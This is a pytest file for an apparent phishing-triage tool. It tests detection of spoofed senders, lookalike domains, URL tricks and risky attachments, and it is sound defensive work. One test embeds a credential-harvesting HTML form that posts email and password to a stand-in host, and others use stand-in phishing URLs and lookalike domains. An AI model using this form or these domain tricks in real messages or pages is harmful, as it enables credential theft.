from __future__ import annotations

import hashlib

import pytest

from phishtriage.analysis import email_signals, lookalike_of
from phishtriage.extract import build_indicators, text_mismatch, unwrap
from phishtriage.models import Attachment, Link
from phishtriage.parser import find_urls, is_routable, parse_eml
from tests.conftest import make_email

EXPECTED = {
    "01_benign_newsletter": set(),
    "02_credential_phish_microsoft": {"AUTH_DMARC_FAIL", "AUTH_SPF_FAIL", "REPLYTO_MISMATCH", "BRAND_IMPERSONATION",
                                      "LOOKALIKE_DOMAIN", "LINK_TEXT_BRAND_MISMATCH", "URL_RECIPIENT_EMBEDDED",
                                      "URGENCY_LANGUAGE", "CREDENTIAL_LANGUAGE"},
    "03_hmrc_refund_phish": {"BRAND_IMPERSONATION", "URL_SHORTENER", "URGENCY_LANGUAGE", "CREDENTIAL_LANGUAGE",
                             "AUTH_SPF_SOFTFAIL"},
    "04_invoice_html_attachment": {"ATTACH_HTML", "ATTACH_HTML_CREDENTIAL_FORM", "REPLYTO_MISMATCH", "RETURNPATH_MISMATCH",
                                   "URGENCY_LANGUAGE"},
    "05_macro_doc_attachment": {"ATTACH_MACRO", "REPLYTO_MISMATCH", "URGENCY_LANGUAGE"},
    "06_ceo_gift_cards": {"PAYMENT_LANGUAGE", "URGENCY_LANGUAGE", "REPLYTO_MISMATCH"},
    "07_credential_phish_microsoft_2": {"AUTH_DMARC_FAIL", "AUTH_SPF_FAIL", "BRAND_IMPERSONATION", "LOOKALIKE_DOMAIN",
                                        "URGENCY_LANGUAGE", "CREDENTIAL_LANGUAGE"},
    "08_legit_microsoft_notice": set(),
    "09_reported_docusign_phish": {"AUTH_DMARC_FAIL", "BRAND_IMPERSONATION", "LOOKALIKE_DOMAIN", "LINK_TEXT_BRAND_MISMATCH"},
    "10_html_smuggling_attachment": {"ATTACH_HTML", "ATTACH_HTML_OBFUSCATION", "REPLYTO_MISMATCH"},
}


@pytest.mark.parametrize("name", sorted(EXPECTED))
def test_sample_signals(name, samples, settings):
    parsed = parse_eml(samples / f"{name}.eml")
    signals = email_signals(parsed, build_indicators(parsed, settings), settings)
    assert {s.id for s in signals} == EXPECTED[name]


def test_parser_headers_and_routable_ips(samples):
    p = parse_eml(samples / "02_credential_phish_microsoft.eml")
    assert (p.from_name, p.from_addr) == ("Microsoft 365 Security", "no-reply@micros0ft-support.test")
    assert p.reply_to == "helpdesk@mailbox-help.test"
    assert p.auth == {"spf": "fail", "dkim": "none", "dmarc": "fail"}
    assert p.received_ips == ["203.0.113.45"]  # the internal 10.0.0.5 hop is dropped
    anchors = [l for l in p.links if l.source == "html-a"]
    assert anchors and anchors[0].text == "https://login.microsoftonline.com/verify"


def test_attachment_hash_is_of_the_decoded_bytes(samples):
    p = parse_eml(samples / "04_invoice_html_attachment.eml")
    (att,) = p.attachments
    assert att.filename == "Invoice_8841.html" and att.content_type == "text/html"
    assert att.sha256 == hashlib.sha256(b'<html><body><h3>Invoice 8841</h3><form action="https://collect.example.test/post" method="post">'
                                        b'<input name="email"><input type="password" name="pw"><button>View invoice</button></form></body></html>').hexdigest()


def test_reported_message_attachment_is_analysed_not_the_wrapper(samples):
    p = parse_eml(samples / "09_reported_docusign_phish.eml")
    assert p.reported_by == "alice@example-corp.test"
    assert p.from_addr == "dse@docusign-secure-sign.test"
    assert p.message_id == "<docusign-phish-0001@docusign-secure-sign.test>"
    assert p.attachments == []  # the forwarded message itself is not an "attachment" to score


@pytest.mark.parametrize("ip,ok", [("203.0.113.5", True), ("8.8.8.8", True), ("10.1.2.3", False),
                                   ("192.168.0.9", False), ("127.0.0.1", False), ("100.64.1.1", False),
                                   ("not-an-ip", False), ("::1", False)])
def test_is_routable(ip, ok):
    assert is_routable(ip) is ok


def test_find_urls_trims_trailing_punctuation():
    assert find_urls("see https://a.test/x, or (https://b.test/y). Done!") == ["https://a.test/x", "https://b.test/y"]


def test_safelinks_wrapper_is_unwrapped():
    wrapped = "https://eur01.safelinks.protection.outlook.com/?url=https%3A%2F%2Fevil.test%2Fp&data=abc"
    assert unwrap(wrapped) == "https://evil.test/p"
    assert unwrap("https://plain.test/x") == "https://plain.test/x"


def test_text_mismatch_needs_a_different_registered_domain(settings):
    same = Link("https://login.example.test/a", "https://www.example.test/a", "html-a")
    other = Link("https://evil.test/a", "https://www.example.test/a", "html-a")
    words = Link("https://evil.test/a", "Click here", "html-a")
    assert text_mismatch(same, settings) is None
    assert text_mismatch(other, settings) == ("www.example.test", "evil.test")
    assert text_mismatch(words, settings) is None


@pytest.mark.parametrize("host,flagged", [
    ("micros0ft-support.test", True), ("microsoft-login.test", True), ("paypa1.test", True),
    ("microsoft.test", True),              # same label, different TLD
    ("login.microsoft.com", False), ("account.microsoft.com", False),
    ("apply.test", False),                 # a normal word one letter from "apple" must not alert
    ("example-shop.test", False)])
def test_lookalike_detection(host, flagged, settings):
    assert any(lookalike_of(host, b) for b in settings.brands) is flagged


def test_url_tricks_are_flagged(settings):
    links = [Link("http://203.0.113.9/login", "", "text"), Link("https://xn--pypal-4ve.test/x", "", "text"),
             Link("https://paypal.com@evil.test/x", "", "text")]
    p = make_email(links=links, from_addr="a@sender.test")
    ids = {s.id for s in email_signals(p, build_indicators(p, settings), settings)}
    assert {"URL_IP_HOST", "URL_PUNYCODE", "URL_USERINFO"} <= ids


def test_allowlisted_hosts_are_skipped_entirely(settings):
    link = Link("https://intranet.example-corp.test/hr", "https://www.example.test/hr", "html-a")
    p = make_email(links=[link])
    ind = build_indicators(p, settings)
    assert ind.urls == [] and ind.allowlisted == ["intranet.example-corp.test"]
    assert not {s.id for s in email_signals(p, ind, settings)} & {"LINK_TEXT_MISMATCH", "URL_SHORTENER"}


def test_attachment_risk_classes(settings):
    names = ["a.exe", "b.docm", "c.pdf.exe", "d.zip", "e.svg", "f.pdf"]
    p = make_email(attachments=[Attachment(n, "application/octet-stream", 1, "ab" * 32) for n in names])
    ids = {s.id for s in email_signals(p, build_indicators(p, settings), settings)}
    assert ids == {"ATTACH_EXECUTABLE", "ATTACH_MACRO", "ATTACH_DOUBLE_EXTENSION", "ATTACH_ARCHIVE", "ATTACH_HTML"}


def test_legitimate_brand_sender_is_not_impersonation(settings):
    p = make_email(from_name="Microsoft account team", from_addr="no-reply@accountprotection.microsoft.com")
    assert not email_signals(p, build_indicators(p, settings), settings)
